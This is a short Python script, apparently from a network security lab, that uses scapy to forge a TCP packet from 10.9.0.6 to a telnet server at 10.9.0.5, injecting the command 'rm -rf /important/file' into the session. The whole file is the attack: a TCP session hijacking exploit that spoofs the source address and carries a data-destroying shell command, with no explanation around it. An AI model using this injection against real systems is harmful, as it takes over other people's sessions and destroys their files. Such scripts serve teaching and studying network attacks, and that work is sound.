#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.6", dst="10.9.0.5")  
tcp = TCP(sport=12345, dport=23, flags="A", seq=1001, ack=1002)  
data = "rm -rf /important/file"
pkt = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
